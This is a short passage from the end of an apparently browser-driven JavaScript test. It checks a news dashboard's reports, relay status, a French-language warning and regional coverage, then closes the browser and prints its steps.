        wire: D.reports.news.some(r => r.outlet === "Radio Tamazuj"),
        paris: covered("FR", D),
        berlin: covered("DE", D),
      };
    });
    assert.ok(got.events > 10 && got.others > 25, "everything else works: " + JSON.stringify(got));
    assert.equal(got.berlin, "nearby");
    if (relay === "up")
      assert.deepEqual([got.relay, got.french, got.wire, got.paris], ["good", "Red wind warning", true, "nearby"]);
    else assert.deepEqual([got.relay, got.french, got.wire, got.paris], ["bad", undefined, false, ""]);
    assert.deepEqual(errs, []);
  });
  await b.close();
}
done();
console.log(steps.join("\n"));
